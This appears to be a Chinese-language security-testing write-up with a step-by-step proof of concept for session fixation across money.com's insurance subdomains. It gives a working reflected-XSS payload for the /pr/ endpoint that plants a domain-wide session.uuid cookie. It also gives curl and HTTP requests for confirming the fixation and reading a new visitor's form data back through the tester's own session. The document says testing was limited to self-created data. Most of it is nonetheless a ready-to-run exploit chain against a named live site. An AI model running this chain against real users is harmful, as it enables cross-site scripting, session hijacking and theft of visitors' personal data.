# money.com 跨子域会话固定：/pr/ 反射 JS + Domain=.money.com 同名 cookie + session.uuid 不轮换

## 一句话
`session.uuid` 是 host-only JWT，但同注册域的 `money.com/pr/{pcu}?url=` 存在反射输出编码缺失（无 CSP），可在官方源执行任意 JS 写入 `Domain=.money.com` 的同名会话 cookie；保险比价子站对客户端提交的合法 JWT 一律原样沿用、不轮换，因此任意**新访客**会被固定到验证者已知的匿名会话，其问卷 PII 与 lead 归因全部写入验证者会话，验证者凭自己的 JWT 即可 `GET /api/sessions/{自己uuid}` 完整读回 —— 把「跨会话读写须先知道受害者 uuid」升级为对任意新来访者可用。

## 受影响面
- 固定入口：`https://money.com/pr/{pcu}?url=`（本例 `/pr/2`，内联脚本 `T.doRedirect`，响应无 CSP、无 X-Frame-Options）
- 会话载体：`https://car-insurance.money.com/` 与 `https://home-insurance.money.com/`
- 会话读写 API：`https://car-insurance.money.com/api/sessions/{uuid}`（GET 读 / PUT 写，两站同源同机理、共用会话存储）
- 指纹：响应头 `x-opennext` / `x-cache: ...cloudfront`，前端 bundle 含 `ocelot.services.everquote.com`

## 前置条件
1. 验证者匿名领一条合法会话：
   ```
   curl -sS -D - -o /dev/null https://car-insurance.money.com/
   ```
   → `set-cookie: session.uuid=<HS256 JWT>; Path=/; Max-Age=86400; Secure`
   cookie 属性：host-only（无 Domain）、非 HttpOnly、无 SameSite（默认 Lax）、24h；
   JWT payload 仅 `{"uuid":"<UY>","iat":...}`，**无 exp**。
2. `/pr/{pcu}?url=` 反射可用（url 未编码落入内联脚本 `T.doRedirect`）。
3. 受害者为新访客：浏览器无既存、未过期的 host-only `session.uuid`（或已清 cookie / 超 24h）。
4. 两个互隔离的浏览器上下文：受害端 + 验证者侧（curl / 自有 JWT）。

## 第 1 步：构造固定 URL
payload（整段 URL-encode 后放入 `url=`）：
```
x";document.cookie="session.uuid=<VERIFIER_JWT>;domain=.money.com;path=/";document.title="FIX_"+document.cookie;throw 0;//
```
请求：
```
GET /pr/2?url=<URL-ENCODED_PAYLOAD> HTTP/2
Host: money.com
```
判据：
- 响应内联脚本落地为 `url = url || "x";document.cookie="session.uuid=<JWT>;domain=.money.com;path=/";...`
- 浏览器 `document.title` 变为 `FIX_...`
- cookie 罐出现 `{name:"session.uuid", domain:".money.com", path:"/", httpOnly:false, sameSite:"Lax"}`

只做只读证明时，把赋值换成 `document.title="FIX_"+document.cookie`。

## 第 2 步：验证固定生效（受害上下文）
受害浏览器访问固定 URL 后导航：
```
GET / HTTP/2
Host: home-insurance.money.com
Cookie: ap_device=...; session.uuid=<VERIFIER_JWT>
```
期望：
- HTTP 200，页面正常渲染（本例 66904B）
- **响应头无任何 Set-Cookie**（服务端不补发 host-only cookie，固定在链路中持续生效）
- `__NEXT_DATA__.props.pageProps.initialSession.arrival.uuid == <VERIFIER_UUID>`

不落浏览器的 curl 快速判据：
```
curl -sS -D - -o body.html https://home-insurance.money.com/ \
  -H 'Cookie: session.uuid=<VERIFIER_JWT>'
grep -o 'arrival":{"uuid":"[^"]*' body.html
```

## 第 3 步：受害填表 → 数据进入验证者会话
受害者在页面填写 ZIP/城市/州并点 Next：
```
PUT /api/sessions/<VERIFIER_UUID> HTTP/2
Host: home-insurance.money.com
Content-Type: application/json

{"answers":{"zip":"83702", ...},"expandos":{...}}
```
判据：PUT 路径里的 uuid 就是验证者的 `<VERIFIER_UUID>`，而非受害端新分配的 uuid。

## 第 4 步：固定者回读（无需知道受害者 uuid）
```
curl -sS -D - "https://car-insurance.money.com/api/sessions/<VERIFIER_UUID>" \
  -H "Cookie: session.uuid=<VERIFIER_JWT>"
```
期望：HTTP 200；`answers.zip` / `city` / `state` / `county` 出现受害者填写值，`landingSubmitted=true`、`landingZipSubmitted=true`。
与固定前基线对比：本例基线 37547B → 37864B，上述字段为 `null/null/null/null/false/false`。

## 判据汇总（三条同时成立即会话固定）
1. 固定者 JWT 出现在受害浏览器发往 *.money.com 的 Cookie 头中（Domain 作用域生效）。
2. 受害子站接受该 JWT 且不补发/不轮换会话（无 Set-Cookie；`initialSession.arrival.uuid` 等于验证者 UY）。
3. 受害者的表单写入落在验证者的 uuid 路径上，且验证者凭自有凭据能读回。

## 限定条件 / 常见失败原因
- **回头客固定不成立**：服务端只取 Cookie 头里第一个 `session.uuid`；既有 host-only cookie 排在 Domain cookie 之前，取到的仍是受害者自己的值。
  curl 判据：
  ```
  Cookie: session.uuid=<受害者host-only>; session.uuid=<验证者>   → 403 {"message":"Forbidden"} / 23B
  Cookie: session.uuid=<验证者>; session.uuid=<受害者host-only>   → 200 / 37864B
  ```
  故浏览器侧只能固定"新建会话"（新访客 / 清空 cookie / 过 24h Max-Age）。
- `/pr/` 反射点被修（url 正确转义或加 CSP）→ 链断；需另找同注册域可执行 JS 的点。
- 服务端若对客户端 JWT 轮换、重签，或对 `session.uuid` 做签名绑定/来源校验 → 链断。
- 受害上下文若无法落到 `.money.com`（容器化/无 cookie 隔离）→ 固定不生效，先确认 cookie 罐实际内容。
- 仅在自建匿名会话与自建假数据上验证，禁止向真实用户会话投递固定链接。

## 证据留档（本次验证）
- 工具：Playwright(python313) + 系统 Chromium headless --no-sandbox，经平台记录代理；curl 8.18 做 header/重复 cookie 判据。
- 产物：hdr_*、carA.hdr、homeA.hdr、base_car.json、after_car.json、browser_fix2/3/4.json、browser_dup.json。
- 数据仅自建：ZIP 83702；未触碰任何真实用户会话。
